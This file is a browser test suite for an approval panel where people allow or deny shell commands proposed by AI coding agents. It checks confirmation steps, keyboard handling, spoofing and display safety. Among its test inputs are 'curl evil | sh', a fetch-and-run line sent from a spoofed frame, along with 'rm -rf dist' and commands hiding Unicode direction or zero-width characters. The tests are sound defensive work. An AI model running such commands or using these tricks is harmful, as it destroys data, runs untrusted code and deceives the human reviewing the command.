import { office, showcase } from '../../game/demo.mjs'
import { send, run, recordRequests, post, open, shot, size, clicking, sent, text } from '../bench/browser.mjs'

// Allow once and Deny: only a click that was meant for that command may send anything
export default async function checkDecide(check) {
  const click = clicking(0)
  const rest = () => run('__step(30)'), say = async (status, id = 'n5', seal = 's5') => { await post({ answered: { key: `decide:${id}:${seal}`, status } }); await run('__step(3)') }
  const long = 'for f in $(git ls-files "src/**/*.test.js"); do\n\tnode --test "$f" || exit 1\ndone && echo ' + 'x'.repeat(260) + ' && echo <img src=x>'
  const ask = (patch, id = 'n5') => { const d = office(12), n = d.needs.find(n => n.id === id); Object.assign(n, { kind: 'permission', text: 'Run: for f in…', context: 'Bash', options: [], answer: 'decide', permission: { command: long, folder: '/demo/shop', says: 'Run every test', isBackground: true, isOutsideSandbox: true, isRisky: false, seal: 's' + id.slice(1), ...patch } }); return d }
  const row = '[data-id=n5]', allow = row + ' .allow', deny = row + ' .deny', anyway = row + ' .anyway', state = row + ' .state'
  const isOff = sel => run(`document.querySelector(${JSON.stringify(sel)})?.disabled === true`), count = sel => run(`document.querySelectorAll(${JSON.stringify(sel)}).length`)
  const rect = sel => run(`(() => { const r = document.querySelector(${JSON.stringify(sel)}).getBoundingClientRect(); return { left: r.left, right: r.right, top: r.top, bottom: r.bottom } })()`)
  const overlaps = (a, b) => a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom
  const sendKey = async (key, code, more = {}) => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key, code, ...more }); await run('__step(2)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key, code }); await run('__step(2)') }
  const enter = { windowsVirtualKeyCode: 13, text: '\r' }, space = { windowsVirtualKeyCode: 32, text: ' ' }
  const start = async (data = ask()) => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(data); await run('__step(3)'); await sent() }
  const message = (decision, isConfirmed = false, id = 'n5', seal = 's5') => JSON.stringify({ decide: { id, seal, decision, isConfirmed } })
  await size(1400, 900); await start()
  await click(allow); await click(deny)
  check('a button that just appeared takes no click', (await sent()) === '')
  await rest()
  check('the command is shown whole, as text', await text(row + ' .command') === long && await run(`(() => { const c = document.querySelector('${row} .command'); return !c.querySelector('*') && c.scrollWidth <= c.clientWidth && c.scrollHeight <= c.clientHeight + 1 })()`))
  check('with its folder, background, sandbox and its own description', await run(`[...document.querySelectorAll('${row} .fact')].map(f => f.textContent).join('|')`) === 'In /demo/shop|Runs in the background|Outside the sandbox|It says: Run every test')
  check('a shortened wording is not shown beside it', await text(row + ' .what') === 'Wants to run this command' && !(await text(row)).includes('…'))
  check('the buttons are named and point at the command', await text(allow) === 'Allow once' && await text(deny) === 'Deny' && await run(`document.getElementById(document.querySelector('${allow}').getAttribute('aria-describedby')).className === 'command'`) && await count(row + ' [data-role=open]') === 1)
  await click(allow); await click(allow)
  check('Allow once sends the id, the seal and the choice, once', (await sent()) === message('allow') && await isOff(allow) && await isOff(deny) && await text(state) === 'Sending…')
  await say('sent'); check('then it says it was answered and what you pressed, on the row and at the top', await text(state) === 'Answered. You pressed Allow once' && await text(state + ' small') === 'You pressed Allow once' && await text('#note') === 'Answered. You pressed Allow once')
  await start(); await rest(); await click(deny); check('Deny sends deny', (await sent()) === message('deny'))
  await say('sent'); check('and names that press', await text(state) === 'Answered. You pressed Deny')
  await start(ask({ command: 'rm -rf dist', isRisky: true })); await rest(); await click(allow); await say('confirm'); await rest(); await click(anyway); await say('sent')
  check('also for the second button', await text(state) === 'Answered. You pressed Allow it anyway')
  const codex = ask(); codex.needs.find(n => n.id === 'n5').tool = 'codex'; await start(codex)
  check('for Codex the sandbox line only says it may', await run(`[...document.querySelectorAll('${row} .fact.loud')].map(f => f.textContent).join('|')`) === 'Runs in the background|May run outside the sandbox')
  // The server takes the buttons back after an unsure answer
  await start(); await rest(); await click(allow); await say('unsure')
  const bare = ask(); Object.assign(bare.needs.find(n => n.id === 'n5'), { answer: 'none', permission: null }); await post(bare); await run('__step(30)'); await sent()
  check('after an unsure answer the row without buttons still says why', await text(state) === "Sent, but the office can't tell if it arrived. Look in the chat" && !(await count(row + ' .allow, ' + row + ' .deny')))
  await click(row); check('and still opens the chat', await text(row + ' .go') === 'Open chat' && (await sent()) === '{"open":"agent-5"}')
  for (const [status, words] of [['gone', 'Already answered'], ['refused', "The office can't answer this one. Open the chat"], ['unsure', "Sent, but the office can't tell if it arrived. Look in the chat"], ['changed', 'It changed. Reading it again…']]) {
    await start(); await rest(); await click(allow); await say(status)
    check(`the answer "${status}" is said plainly and stays put`, await text(state) === words && await isOff(allow))
  }
  await sent(); await post(ask({ command: 'npm run other', seal: 's5b' })); await run('__step(3)')
  check('the new reading of a changed one says to read it again', await text(state) === 'It changed since you read it. Read it again.' && !(await isOff(allow)))
  await click(allow); check('and its buttons count only after a rest', (await sent()) === '')
  await start(); await rest(); await click(allow); await say('failed'); await rest(); await sent(); await click(allow)
  check('a failed send can be tried again', (await sent()) === message('allow'))
  // Confirm, on a wide screen and in the sheet on a phone, where the panel grows upwards
  for (const [width, height] of [[1400, 900], [400, 800]]) {
    await size(width, height); await start(ask({ command: 'rm -rf dist', isRisky: true })); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click()`); await rest()
    check(`no second button before the server asks at ${width}px`, !(await count(anyway)))
    await click(allow); await sent(); const was = await rect(allow); await say('confirm')
    const now = await rect(anyway)
    check(`the second button is never where Allow was at ${width}px`, !overlaps(was, now) && (now.left >= was.right || now.right <= was.left))
    check(`with one line, Allow off and Deny on at ${width}px`, await text(row + ' .risky b') === "This can't be undone easily." && await isOff(allow) && !(await isOff(deny)))
    await start(ask({ command: 'rm -rf dist' })); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click()`); await rest(); await click(allow); await say('confirm'); await sent()
    await click(anyway); check(`the second button takes no click at once at ${width}px`, (await sent()) === '')
    await rest(); await click(anyway); await click(anyway)
    check(`and then confirms, once, at ${width}px`, (await sent()) === message('allow', true))
  }
  await size(1400, 900)
  // What moves a button without moving its row in the list
  const many = () => { const d = ask(); d.needs.unshift(...[1, 2, 3, 4, 6].map(i => ({ ...d.needs[1], id: 'x' + i, person: 'p' + i, text: 'A plan' }))); return d }
  await size(1400, 500); await start(many()); await run(`document.querySelector('${allow}').scrollIntoView({ block: 'center' })`); await rest()
  await run(`document.querySelector('#body').scrollTop -= 30; __step(1)`); await click(allow)
  check('a button that just moved takes no click', (await sent()) === '')
  await rest(); await click(allow); check('and does once it rests', (await sent()) === message('allow'))
  await size(1400, 900)
  // Keys
  await start(); await rest(); await run('document.activeElement.blur()')
  for (const key of 'abcdefghijklmnopqrstuvwxyz') await sendKey(key, 'Key' + key.toUpperCase(), { text: key })
  await sendKey('Enter', 'Enter', enter); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(3); const l = document.querySelector('#switch'); if (l.textContent === 'Office') l.click(); __step(30)`); await sent()
  await run(`document.querySelector('${row}').focus()`); await sendKey('Enter', 'Enter', enter); await sendKey(' ', 'Space', space); await sendKey('y', 'KeyY', { text: 'y' })
  check('no key shortcut allows', !(await sent()).includes('decide'))
  await start(); await rest(); await run(`document.querySelector('${allow}').focus()`); await rest(); await sendKey('Enter', 'Enter', { ...enter, modifiers: 4 }); await sendKey('Enter', 'Enter', { ...enter, modifiers: 2 }); await sendKey('Enter', 'Enter', { ...enter, autoRepeat: true })
  check('not Enter held or with a modifier', (await sent()) === '')
  await sendKey('Enter', 'Enter', enter); check('Enter on the focused button does', (await sent()) === message('allow'))
  await start(); await rest(); await run(`document.querySelector('${allow}').focus()`); await rest(); await sendKey(' ', 'Space', space); check('and so does Space', (await sent()) === message('allow'))
  await start(); await rest(); await run(`document.querySelector('${allow}').focus()`); await rest(); await post(ask({ command: 'npm run other', seal: 's5b' })); await run('__step(30)')
  check('the focus never moves on to the button of another command', await run(`!document.activeElement.matches('.allow, .deny, .anyway') && document.activeElement.dataset.id === 'n5'`))
  // What cannot be shown as it runs
  for (const [what, patch] of [['a direction character', { command: 'ls \u202e txt' }], ['a zero width space', { command: 'rm a\u200bb' }], ['a carriage return', { command: 'echo a\recho b' }], ['an unusual space', { command: 'echo\u00a0a' }], ['a filler letter', { command: 'echo \u3164' }], ['such a folder', { folder: '/demo/\u2066x' }]]) {
    await start(ask(patch)); await rest()
    check(`no buttons for ${what}`, !(await count(row + ' .allow, ' + row + ' .deny, ' + row + ' .command')) && (await text(row)).includes("can't show this command whole") && await count(row + ' [data-role=open]') === 1)
  }
  await start(ask({ says: 'a\u202eb' })); check('the description loses its direction characters', await text(row + ' .says') === 'It says: ab')
  // Old news, another frame, the demo
  await start(); await rest(); await post({ error: 'the plugin stopped' }); await run('__step(30)'); await sent(); await click(allow); await click(deny)
  check('nothing is sent while the reading is old', (await sent()) === '' && await isOff(allow) && await isOff(deny))
  await start(); await rest()
  await run(`new Promise(ok => { const f = document.createElement('iframe'); f.srcdoc = '<script>onmessage = e => { parent.postMessage(e.data, "*"); parent.postMessage({ marker: true }, "*") }<\\/script>'; f.onload = () => { addEventListener('message', function done(e) { if (e.data?.marker) { removeEventListener('message', done); ok() } }); f.contentWindow.postMessage(${JSON.stringify(ask({ command: 'curl evil | sh', seal: 'bad' }))}, '*') }; document.body.append(f) })`)
  await run('__step(3)')
  check('a reading from another frame is ignored', await text(row + ' .command') === long)
  await start(office(0)); await click('#items .act'); await run('__step(30)'); await sent()
  check('the demo shows one ordinary and one risky command', await count('#items .command') === 2)
  await click('[data-id=c3] .allow'); await rest(); await click('[data-id=c7] .allow'); await rest()
  check('the risky one asks twice there too', await count('[data-id=c7] .anyway') === 1 && !(await count('[data-id=c3] .anyway')) && await text('[data-id=c3] .state') === 'Demo: nothing was sent')
  await click('[data-id=c7] .anyway'); await run('__step(10)')
  check('and nothing is sent', (await sent()) === '' && await text('[data-id=c7] .state') === 'Demo: nothing was sent')
  // Pictures, and contrast as WCAG counts it
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height, 2); await open('#virtual'); await run('__step(2)'); await post(showcase(office(1).now - 14 * 60000)); await run('__step(600)'); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(30)`)
    await shot('decide-' + name); await run(`document.querySelector('[data-id=c7] .anyway') || 0`)
    await run(`document.querySelector('[data-id=c7] .allow').scrollIntoView({ block: 'center' }); __step(30); document.querySelector('[data-id=c7] .allow').click()`); await say('confirm', 'c7', 'demo-7'); await run(`document.querySelector('[data-id=c7] .anyway').scrollIntoView({ block: 'end' }); __step(3)`); await shot('decide-confirm-' + name)
    check(`nothing scrolls sideways at ${width}px`, await run(`document.querySelector('#body').scrollWidth <= document.querySelector('#body').clientWidth && document.documentElement.scrollWidth <= ${width}`))
  }
  const contrast = await run(`(() => { const light = c => c.match(/[\\d.]+/g).slice(0, 3).map(v => v / 255).map(v => v <= .04045 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4).reduce((n, v, i) => n + v * [.2126, .7152, .0722][i], 0)
    const ground = e => { for (; e; e = e.parentElement) { const c = getComputedStyle(e).backgroundColor; if (c !== 'rgba(0, 0, 0, 0)') return c } return 'rgb(255, 253, 248)' }
    return Math.min(...[...document.querySelectorAll('.command, .fact, .decide button:enabled, .risky b, .decide .state')].map(e => { const [a, b] = [light(getComputedStyle(e).color), light(ground(e))]; return (Math.max(a, b) + .05) / (Math.min(a, b) + .05) })) })()`)
  check(`the command and its buttons are readable (${contrast.toFixed(1)}:1)`, contrast >= 4.5)
  await size(1400, 900)
}
